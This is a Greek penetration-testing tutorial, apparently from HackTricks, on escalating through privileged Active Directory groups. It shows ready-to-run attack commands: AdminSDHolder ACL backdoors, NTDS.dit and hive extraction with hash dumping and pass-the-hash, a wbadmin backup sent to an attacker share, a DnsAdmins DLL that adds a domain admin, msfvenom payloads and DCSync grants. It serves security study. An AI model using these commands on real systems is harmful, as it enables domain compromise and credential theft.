# <span class="translation-source-anchor" id="privileged-groups"></span>Προνομιούχες ομάδες

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>Γνωστές ομάδες με δικαιώματα διαχείρισης

- **Administrators**
- **Domain Admins**
- **Enterprise Admins**

## Account Operators

Αυτή η ομάδα έχει το δικαίωμα να δημιουργεί λογαριασμούς και ομάδες που δεν είναι διαχειριστές στον τομέα. Επιπλέον, επιτρέπει την τοπική σύνδεση στον Domain Controller (DC).

Για να προσδιοριστούν τα μέλη αυτής της ομάδας, εκτελείται η ακόλουθη εντολή:

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

Επιτρέπεται η προσθήκη νέων χρηστών, καθώς και η τοπική σύνδεση στον DC.<sup>[[1]](#references)</sup>

Μια διαδρομή υπό προϋποθέσεις από τη διαχείριση λογαριασμών έως την πρόσβαση ως τοπικός διαχειριστής είναι μια **συνηθισμένη ομάδα στην οποία έχει ανατεθεί δικαίωμα ανάγνωσης του κωδικού πρόσβασης LAPS ενός υπολογιστή**. Ελέγξτε τα αποτελεσματικά δικαιώματα εγγραφής μελών στη συγκεκριμένη ομάδα, αν είναι προστατευμένη και αν ένας νέος λογαριασμός ή ένας λογαριασμός υπό τον έλεγχό σας μπορεί πράγματι να γίνει μέλος της. Ανανεώστε το διακριτικό του λογαριασμού πριν δοκιμάσετε το δικαίωμα ανάγνωσης LAPS στον υπολογιστή-στόχο. Για το κρυπτογραφημένο Windows LAPS, το δικαίωμα ανάγνωσης καταλόγου και η εξουσιοδότηση αποκρυπτογράφησης του κωδικού πρόσβασης είναι ξεχωριστές απαιτήσεις· η συμμετοχή σε ομάδα ή η συμμετοχή στην ομάδα Account Operators από μόνη της δεν εξασφαλίζει καμία από τις δύο. Δείτε το [πεδίο εφαρμογής της ομάδας Account Operators της Microsoft](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) και την [ανάθεση δικαιωμάτων Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory).

## <span class="translation-source-anchor" id="adminsdholder-group"></span>Ομάδα AdminSDHolder

Η Λίστα Ελέγχου Πρόσβασης (ACL) της ομάδας **AdminSDHolder** είναι κρίσιμη, καθώς ορίζει δικαιώματα για όλες τις «προστατευμένες ομάδες» στο Active Directory, συμπεριλαμβανομένων των ομάδων με υψηλά προνόμια. Αυτός ο μηχανισμός διασφαλίζει την ασφάλεια αυτών των ομάδων, αποτρέποντας μη εξουσιοδοτημένες τροποποιήσεις.

Ένας επιτιθέμενος θα μπορούσε να το εκμεταλλευτεί αυτό τροποποιώντας την ACL της ομάδας **AdminSDHolder** και εκχωρώντας πλήρη δικαιώματα σε έναν τυπικό χρήστη. Αυτό θα έδινε ουσιαστικά σε αυτόν τον χρήστη τον πλήρη έλεγχο όλων των προστατευμένων ομάδων. Αν τα δικαιώματα αυτού του χρήστη τροποποιηθούν ή αφαιρεθούν, θα επανέλθουν αυτόματα μέσα σε μία ώρα, λόγω του σχεδιασμού του συστήματος.<sup>[[14]](#references)</sup>

Η πρόσφατη τεκμηρίωση των Windows Server εξακολουθεί να χαρακτηρίζει αρκετές ενσωματωμένες ομάδες τελεστών ως **προστατευμένα** αντικείμενα (`Account Operators`, `Backup Operators`, `Print Operators`, `Server Operators`, `Domain Admins`, `Enterprise Admins`, `Key Admins`, `Enterprise Key Admins` κ.λπ.). Η διεργασία **SDProp** εκτελείται στον **PDC Emulator** κάθε 60 λεπτά από προεπιλογή, ορίζει το `adminCount=1` και απενεργοποιεί την κληρονομικότητα στα προστατευμένα αντικείμενα. Αυτό είναι χρήσιμο τόσο για τη διατήρηση της πρόσβασης όσο και για τον εντοπισμό παρωχημένων προνομιούχων χρηστών που αφαιρέθηκαν από μια προστατευμένη ομάδα, αλλά εξακολουθούν να έχουν την ACL χωρίς κληρονομικότητα.<sup>[[12]](#references)</sup>

Οι εντολές για την εξέταση των μελών και την τροποποίηση των δικαιωμάτων περιλαμβάνουν:

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

Ένα script είναι διαθέσιμο για την επιτάχυνση της διαδικασίας επαναφοράς: [Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1).

Για περισσότερες λεπτομέρειες, επισκεφθείτε το [ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ad-recycle-bin"></span>Κάδος Ανακύκλωσης AD

Η ορατότητα των διαγραμμένων αντικειμένων ελέγχεται από τα πραγματικά δικαιώματα καταλόγου· το όνομα μιας ομάδας από μόνο του δεν αποδεικνύει ότι η τρέχουσα ταυτότητα μπορεί να παραθέσει ή να επαναφέρει ένα αντικείμενο. Ο Κάδος Ανακύκλωσης AD πρέπει να είχε ενεργοποιηθεί πριν από τη διαγραφή για να είναι δυνατή η πλήρης επαναφορά, ενώ για την επαναφορά απαιτούνται επίσης το δικαίωμα Reanimate-Tombstones στη ρίζα του naming context, δικαιώματα μετονομασίας και CREATE_CHILD στο container προορισμού. Οι [οδηγίες της Microsoft για τον Κάδο Ανακύκλωσης](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) και οι [κανόνες εξουσιοδότησης για την αναίρεση διαγραφής](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004) διακρίνουν αυτές τις προϋποθέσεις. Μια εξουσιοδοτημένη ταυτότητα με δικαίωμα ανάγνωσης διαγραμμένων αντικειμένων μπορεί να επιθεωρήσει εγγραφές που ενδέχεται να αποκαλύπτουν ευαίσθητες πληροφορίες:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

Αυτό είναι χρήσιμο για την **ανάκτηση προηγούμενων διαδρομών προνομίων**. Τα διαγραμμένα αντικείμενα μπορεί να εξακολουθούν να αποκαλύπτουν τα `lastKnownParent`, `memberOf`, `sIDHistory`, `adminCount`, παλιά SPN ή το DN μιας διαγραμμένης προνομιούχας ομάδας, η οποία μπορεί αργότερα να αποκατασταθεί από άλλον χειριστή.

Τα χαρακτηριστικά που ορίζονται από εφαρμογές μπορεί επίσης να διατηρούν παλιό υλικό διαπιστευτηρίων όσο ένα αντικείμενο παραμένει σε διαγραμμένη κατάσταση. Αντιμετωπίστε το ως ξεχωριστό στοιχείο προς διερεύνηση: η τρέχουσα ταυτότητα πρέπει να έχει δικαίωμα απαρίθμησης του διαγραμμένου αντικειμένου **και** ανάγνωσης αυτού του χαρακτηριστικού, η τιμή πρέπει να είναι αξιοποιήσιμο διαπιστευτήριο και μια ακόμη ενεργή οντότητα principal πρέπει να το αποδέχεται. Η συμμετοχή σε ομάδα ή το όνομα ενός διαγραμμένου λογαριασμού από μόνα τους δεν αποδεικνύουν κανένα από αυτά τα βήματα· αποφύγετε την εμφάνιση τιμών διαπιστευτηρίων κατά την τακτική απαρίθμηση. Η [τεκμηρίωση της Microsoft για τον Κάδο Ανακύκλωσης](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) περιγράφει τη διατήρηση χαρακτηριστικών μετά τη διαγραφή.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>Αναβίωση διαγραμμένου λογαριασμού μέσω εκχωρημένων ACL

Το αποτέλεσμα `WRITE` ενός εργαλείου ACL για έναν διαγραμμένο λογαριασμό αποτελεί ένδειξη, όχι απόδειξη ότι όλα τα δικαιώματα αναίρεσης διαγραφής είναι ενεργά.<sup>[[18]](#references)</sup> Εξετάστε απευθείας το ACL του διαγραμμένου αντικειμένου και το `lastKnownParent`· οι διαδρομές του BloodHound ενδέχεται να παραλείπουν τα ACL διαγραμμένων αντικειμένων.<sup>[[19]](#references)</sup> Ένας λογαριασμός που αποκαταστάθηκε μπορεί να διατηρεί το hash του κωδικού πρόσβασής του, αλλά η αποκατάστασή του δεν αποκαλύπτει τον κωδικό πρόσβασης ούτε παρέχει δικαιώματα επαναφοράς κωδικού πρόσβασης. Για τον έλεγχο ταυτότητας εξακολουθούν να απαιτούνται έγκυρα διαπιστευτήρια.<sup>[[19]](#references)</sup>

Για να απαριθμήσετε κρυφούς διαγραμμένους λογαριασμούς και να επιβεβαιώσετε το δικαίωμα αναβίωσης από Linux, χρησιμοποιήστε το `bloodyAD` με τα LDAP controls για ανακυκλωμένα αντικείμενα και απενεργοποιημένους συνδέσμους. Στη συνέχεια, αποκαταστήστε τον επιλεγμένο λογαριασμό χρησιμοποιώντας το `sAMAccountName` του. Αντικαταστήστε το παράδειγμα τομέα, κεντρικού υπολογιστή και ταυτότητας με τα στοιχεία του περιβάλλοντος που αξιολογείται· επαληθεύστε το DN του στόχου και το `lastKnownParent` πριν από την εγγραφή.<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>Πρόσβαση στον Ελεγκτή Τομέα

Η πρόσβαση σε αρχεία στον DC είναι περιορισμένη, εκτός αν ο χρήστης ανήκει στην ομάδα `Server Operators`, κάτι που αλλάζει το επίπεδο πρόσβασης.

### <span class="translation-source-anchor" id="privilege-escalation"></span>Κλιμάκωση προνομίων

Χρησιμοποιώντας το `PsService` ή το `sc` από το Sysinternals, μπορεί κανείς να επιθεωρήσει και να τροποποιήσει τα δικαιώματα υπηρεσιών. Η ομάδα `Server Operators`, για παράδειγμα, έχει πλήρη έλεγχο σε ορισμένες υπηρεσίες, επιτρέποντας την εκτέλεση αυθαίρετων εντολών και την κλιμάκωση προνομίων:<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

Αυτή η εντολή αποκαλύπτει ότι οι `Server Operators` έχουν πλήρη πρόσβαση, επιτρέποντας τον χειρισμό υπηρεσιών για την απόκτηση αυξημένων προνομίων.

## Backup Operators

Η συμμετοχή στην ομάδα `Backup Operators` μπορεί να παρέχει τα `SeBackupPrivilege` και `SeRestorePrivilege` σε έναν κεντρικό υπολογιστή, ανάλογα με την τοπική πολιτική του και τη συνεδρία σύνδεσης. Ελέγξτε το **ενεργό token της διεργασίας που εκτελεί τις εντολές** με τις εντολές `whoami /groups` και `whoami /priv`: η συμμετοχή στην ομάδα από μόνη της δεν αποδεικνύει ότι το `SeBackupPrivilege` υπάρχει και είναι ενεργοποιημένο. Αν το προνόμιο υπάρχει αλλά είναι απενεργοποιημένο, μπορεί να ενεργοποιηθεί σε αυτό το token· αν απουσιάζει ή έχει αφαιρεθεί, αυτές οι λειτουργίες δημιουργίας αντιγράφων ασφαλείας δεν μπορούν να το χρησιμοποιήσουν. Το `SeBackupPrivilege` υποστηρίζει προστατευμένες **αναγνώσεις** μέσω API που λαμβάνουν υπόψη τη δημιουργία αντιγράφων ασφαλείας (για παράδειγμα, `FILE_FLAG_BACKUP_SEMANTICS` ή `robocopy /B`)· το `SeRestorePrivilege` είναι ξεχωριστό προνόμιο για λειτουργίες επαναφοράς/εγγραφής. Οι συνηθισμένες καταχωρίσεις καταλόγων και αντιγραφές δεν χρησιμοποιούν απαραίτητα σημασιολογία δημιουργίας αντιγράφων ασφαλείας.<sup>[[1]](#references)</sup>

Για να εμφανίσετε τα μέλη της ομάδας, εκτελέστε:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>Τοπική επίθεση

Σε έναν κεντρικό υπολογιστή όπου το ενεργό token διαθέτει το `SeBackupPrivilege`, το ακόλουθο αντίγραφο με επίγνωση αντιγράφων ασφαλείας μπορεί να διαβάσει ένα προστατευμένο αρχείο:

1. Εισαγάγετε τις απαραίτητες βιβλιοθήκες:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. Αν το προνόμιο είναι παρόν αλλά απενεργοποιημένο, ενεργοποιήστε το και επαληθεύστε την κατάστασή του σε αυτήν τη διεργασία:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. Αντιγράψτε ένα αρχείο από έναν κατάλογο με περιορισμένη πρόσβαση, για παράδειγμα:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>Επίθεση AD

Το `NTDS.dit` είναι η βάση δεδομένων του Active Directory σε έναν **ελεγκτή τομέα (DC)**. Αυτή η μέθοδος απαιτεί κατάλληλο token στον DC και πρόσβαση στον τόμο που περιέχει τη βάση δεδομένων· η συμμετοχή στην ομάδα Backup Operators σε άλλο σημείο δεν παρέχει πρόσβαση σε συγκεκριμένο DC. Μια ενεργή βάση δεδομένων είναι συνήθως κλειδωμένη, γι’ αυτό χρησιμοποιήστε ένα προσβάσιμο shadow copy ή άλλη δυνατότητα δημιουργίας αντιγράφων ασφαλείας πριν την αντιγράψετε. Η δημιουργία ή η έκθεση ενός shadow copy εξαρτάται επίσης από τη ρύθμιση VSS του host και τα δικαιώματα του καλούντος. Το παρακάτω παράδειγμα υποθέτει ότι ο DC αποθηκεύει το `NTDS.dit` στη μονάδα `C:` στη διαδρομή `\Windows\NTDS`· προσαρμόστε τον τόμο και τη διαδρομή, αν αυτό δεν ισχύει.

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>Χρήση του diskshadow.exe

1. Αν επιτρέπεται, δημιουργήστε και εκθέστε ένα shadow copy της μονάδας `C:` του DC ως `F:`:

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. Αντιγράψτε το `NTDS.dit` από το σκιώδες αντίγραφο:

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

Εναλλακτικά, χρησιμοποιήστε το `robocopy` για την αντιγραφή αρχείων:

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. Αποθηκεύστε την κυψέλη `SYSTEM` του DC για εξαγωγή εκτός σύνδεσης. Η `SAM` είναι η βάση δεδομένων τοπικών λογαριασμών στα συστήματα-μέλη· η κυψέλη `SAM` ενός DC δεν υποκαθιστά το `NTDS.dit` ούτε αποτελεί πηγή του hash του Administrator του domain:

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. Μεταφέρετε τα `ntds.dit` και `SYSTEM.SAV` στον υπολογιστή ανάλυσης και εξαγάγετε τα hashes των λογαριασμών του domain. Ένα αποθηκευμένο hive `SAM` από ένα σύστημα-μέλος, μαζί με το αντίστοιχο hive `SYSTEM`, δίνει τα hashes των τοπικών λογαριασμών:

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. Εάν ανακτήθηκε hash διαχειριστή **τομέα** από το `NTDS.dit`, μπορεί να δοκιμαστεί για έλεγχο ταυτότητας στον τομέα. Ένα τοπικό hash διαχειριστή από το `SAM.SAV` είναι διαφορετικό διαπιστευτήριο και δεν πραγματοποιεί έλεγχο ταυτότητας ως διαχειριστής του τομέα.<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>Χρήση του wbadmin.exe

1. Ρυθμίστε ένα σύστημα αρχείων NTFS για τον διακομιστή SMB στο μηχάνημα του επιτιθέμενου και αποθηκεύστε προσωρινά τα διαπιστευτήρια SMB στο μηχάνημα-στόχο.
2. Χρησιμοποιήστε το `wbadmin.exe` για τη δημιουργία αντιγράφου ασφαλείας του συστήματος και την εξαγωγή του `NTDS.dit`:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

Για μια πρακτική επίδειξη, δείτε το [ΒΙΝΤΕΟ ΕΠΙΔΕΙΞΗΣ ΜΕ ΤΟ IPPSEC](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s).

## DnsAdmins

Τα μέλη της ομάδας **DnsAdmins** μπορούν να εκμεταλλευτούν τα προνόμιά τους για να φορτώσουν ένα αυθαίρετο DLL με προνόμια SYSTEM σε έναν διακομιστή DNS, ο οποίος συχνά φιλοξενείται σε ελεγκτές τομέα. Αυτή η δυνατότητα παρέχει σημαντικές δυνατότητες εκμετάλλευσης.

Για να εμφανίσετε τα μέλη της ομάδας DnsAdmins, χρησιμοποιήστε:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>Εκτέλεση αυθαίρετου DLL (CVE‑2021‑40469)

> [!NOTE]
> Αυτή η ευπάθεια επιτρέπει την εκτέλεση αυθαίρετου κώδικα με προνόμια SYSTEM στην υπηρεσία DNS (συνήθως μέσα στους DC). Αυτό το ζήτημα διορθώθηκε το 2021.

Τα μέλη μπορούν να κάνουν τον διακομιστή DNS να φορτώσει ένα αυθαίρετο DLL (είτε τοπικά είτε από ένα απομακρυσμένο κοινόχρηστο στοιχείο) χρησιμοποιώντας εντολές όπως:

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

Η επανεκκίνηση της υπηρεσίας DNS (η οποία ενδέχεται να απαιτεί πρόσθετα δικαιώματα) είναι απαραίτητη για να φορτωθεί το DLL:

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

Για περισσότερες λεπτομέρειες σχετικά με αυτό το διάνυσμα επίθεσης, ανατρέξτε στο ired.team.

#### Mimilib.dll

Είναι επίσης εφικτό να χρησιμοποιηθεί το mimilib.dll για την εκτέλεση εντολών, τροποποιώντας το ώστε να εκτελεί συγκεκριμένες εντολές ή reverse shells. [Δείτε αυτήν την ανάρτηση](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html) για περισσότερες πληροφορίες.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>Εγγραφή WPAD για MitM

Οι DnsAdmins μπορούν να χειραγωγήσουν εγγραφές DNS για να πραγματοποιήσουν επιθέσεις Man-in-the-Middle (MitM), δημιουργώντας μια εγγραφή WPAD αφού απενεργοποιήσουν την καθολική λίστα αποκλεισμού ερωτημάτων. Εργαλεία όπως το Responder ή το Inveigh μπορούν να χρησιμοποιηθούν για πλαστογράφηση και καταγραφή της κίνησης δικτύου.

### <span class="translation-source-anchor" id="event-log-readers"></span>Αναγνώστες αρχείων καταγραφής συμβάντων
Τα μέλη μπορούν να έχουν πρόσβαση στα αρχεία καταγραφής συμβάντων, βρίσκοντας ενδεχομένως ευαίσθητες πληροφορίες, όπως κωδικούς πρόσβασης σε απλό κείμενο ή λεπτομέρειες εκτέλεσης εντολών:

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## Exchange Windows Permissions

Αυτή η ομάδα μπορεί να τροποποιήσει τις DACL στο αντικείμενο του domain, αποκτώντας ενδεχομένως προνόμια DCSync. Οι τεχνικές κλιμάκωσης προνομίων που εκμεταλλεύονται αυτή την ομάδα περιγράφονται λεπτομερώς στο αποθετήριο GitHub Exchange-AD-Privesc.

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

Αν μπορείτε να ενεργήσετε ως μέλος αυτής της ομάδας, η κλασική κατάχρηση είναι να εκχωρήσετε σε ένα υποκείμενο ασφαλείας που ελέγχεται από τον εισβολέα τα δικαιώματα αναπαραγωγής που απαιτούνται για το [DCSync](dcsync.md):

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

Ιστορικά, το **PrivExchange** συνδύαζε πρόσβαση σε γραμματοκιβώτια, εξαναγκασμό του Exchange να πραγματοποιήσει authentication και αναμετάδοση LDAP, ώστε να αποκτήσει πρόσβαση σε αυτό το ίδιο primitive. Ακόμα και όπου η διαδρομή αναμετάδοσης έχει μετριαστεί, η άμεση συμμετοχή στην ομάδα `Exchange Windows Permissions` ή ο έλεγχος ενός διακομιστή Exchange εξακολουθεί να αποτελεί διαδρομή υψηλής αξίας προς δικαιώματα αναπαραγωγής του τομέα.

## Hyper-V Administrators

Οι Hyper-V Administrators έχουν πλήρη πρόσβαση στο Hyper-V, η οποία μπορεί να αξιοποιηθεί για την απόκτηση ελέγχου των εικονικοποιημένων Domain Controllers. Αυτό περιλαμβάνει την κλωνοποίηση ενεργών DC και την εξαγωγή NTLM hashes από το αρχείο NTDS.dit.

### <span class="translation-source-anchor" id="exploitation-example"></span>Παράδειγμα εκμετάλλευσης

Η πρακτική κατάχρηση συνήθως αφορά **πρόσβαση εκτός σύνδεσης στους δίσκους/στα checkpoints των DC** και όχι παλιά κόλπα LPE στο επίπεδο του host. Με πρόσβαση στον host του Hyper-V, ένας operator μπορεί να δημιουργήσει checkpoint ή να εξαγάγει έναν εικονικοποιημένο Domain Controller, να προσαρτήσει το VHDX και να εξαγάγει τα `NTDS.dit`, `SYSTEM` και άλλα μυστικά χωρίς να αγγίξει το LSASS μέσα στο guest:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

Από εκεί, επαναχρησιμοποιήστε τη ροή εργασιών `Backup Operators` για να αντιγράψετε το `Windows\NTDS\ntds.dit` και τις ομάδες μητρώου ενώ το σύστημα είναι εκτός σύνδεσης. Σχετική ροή εργασιών για αρχεία αντιγράφων ασφαλείας:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## Group Policy Creators Owners	

Αυτή η ομάδα επιτρέπει στα μέλη της να δημιουργούν Group Policies στον τομέα. Ωστόσο, τα μέλη της δεν μπορούν να εφαρμόζουν πολιτικές ομάδας σε χρήστες ή ομάδες ούτε να επεξεργάζονται υπάρχοντα GPO.

Η σημαντική λεπτομέρεια είναι ότι ο **δημιουργός γίνεται κάτοχος του νέου GPO** και συνήθως αποκτά αρκετά δικαιώματα για να το επεξεργαστεί στη συνέχεια. Αυτό σημαίνει ότι αυτή η ομάδα είναι ενδιαφέρουσα όταν μπορείτε είτε να:

- δημιουργήσετε ένα κακόβουλο GPO και να πείσετε έναν διαχειριστή να το συνδέσει με μια OU/έναν τομέα-στόχο
- επεξεργαστείτε ένα GPO που δημιουργήσατε και είναι ήδη συνδεδεμένο σε κάποιο χρήσιμο σημείο
- καταχραστείτε ένα άλλο δικαίωμα που έχει εκχωρηθεί και σας επιτρέπει να συνδέετε GPO, ενώ αυτή η ομάδα σάς δίνει τη δυνατότητα επεξεργασίας

Στην πράξη, η κατάχρηση συνήθως περιλαμβάνει την προσθήκη μιας **Άμεσης εργασίας**, ενός **script εκκίνησης**, μιας αλλαγής στη **συμμετοχή στην ομάδα τοπικών διαχειριστών** ή μιας αλλαγής στην **αντιστοίχιση δικαιωμάτων χρήστη** μέσω αρχείων πολιτικής που υποστηρίζονται από το SYSVOL.<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

Αν επεξεργάζεστε το GPO χειροκίνητα μέσω του `SYSVOL`, θυμηθείτε ότι η αλλαγή από μόνη της δεν αρκεί: πρέπει επίσης να ενημερωθούν τα `versionNumber`, `GPT.ini` και, μερικές φορές, το `gPCMachineExtensionNames`, διαφορετικά οι πελάτες θα αγνοήσουν την ανανέωση της πολιτικής.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="organization-management"></span>Διαχείριση οργανισμού

Σε περιβάλλοντα όπου έχει αναπτυχθεί το **Microsoft Exchange**, μια ειδική ομάδα, γνωστή ως **Organization Management**, διαθέτει σημαντικές δυνατότητες. Αυτή η ομάδα έχει προνόμια **πρόσβασης στα γραμματοκιβώτια όλων των χρηστών του τομέα** και διατηρεί **πλήρη έλεγχο της οργανικής μονάδας (OU) 'Microsoft Exchange Security Groups'**. Αυτός ο έλεγχος περιλαμβάνει την ομάδα **`Exchange Windows Permissions`**, η οποία μπορεί να αξιοποιηθεί για κλιμάκωση προνομίων.

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>Εκμετάλλευση προνομίων και εντολές

#### Print Operators

Τα μέλη της ομάδας **Print Operators** διαθέτουν διάφορα προνόμια, μεταξύ των οποίων και το **`SeLoadDriverPrivilege`**, το οποίο τους επιτρέπει να **συνδέονται τοπικά σε έναν ελεγκτή τομέα**, να τον τερματίζουν και να διαχειρίζονται εκτυπωτές. Για την εκμετάλλευση αυτών των προνομίων, ειδικά αν το **`SeLoadDriverPrivilege`** δεν είναι ορατό σε μη ανυψωμένο περιβάλλον, είναι απαραίτητη η παράκαμψη του Έλεγχου λογαριασμού χρήστη (UAC).<sup>[[1]](#references)</sup>

Για να εμφανιστούν τα μέλη αυτής της ομάδας, χρησιμοποιείται η ακόλουθη εντολή PowerShell:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

Στους ελεγκτές τομέα, αυτή η ομάδα είναι επικίνδυνη, επειδή η προεπιλεγμένη πολιτική ελεγκτών τομέα εκχωρεί το **`SeLoadDriverPrivilege`** στην ομάδα `Print Operators`. Αν αποκτήσετε ένα ανυψωμένο token για ένα μέλος αυτής της ομάδας, μπορείτε να ενεργοποιήσετε το προνόμιο και να φορτώσετε ένα υπογεγραμμένο αλλά ευάλωτο πρόγραμμα οδήγησης, ώστε να αποκτήσετε πρόσβαση στον πυρήνα/στο SYSTEM.<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> Για λεπτομέρειες σχετικά με τον χειρισμό token, ανατρέξτε στην ενότητα [Access Tokens](../windows-local-privilege-escalation/access-tokens.md).

#### Remote Desktop Users

Στα μέλη αυτής της ομάδας εκχωρείται πρόσβαση σε υπολογιστές μέσω του Remote Desktop Protocol (RDP). Για την απαρίθμηση αυτών των μελών, διατίθενται εντολές PowerShell:

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

Περισσότερες πληροφορίες σχετικά με την εκμετάλλευση του RDP μπορείτε να βρείτε σε εξειδικευμένες πηγές για δοκιμές διείσδυσης.

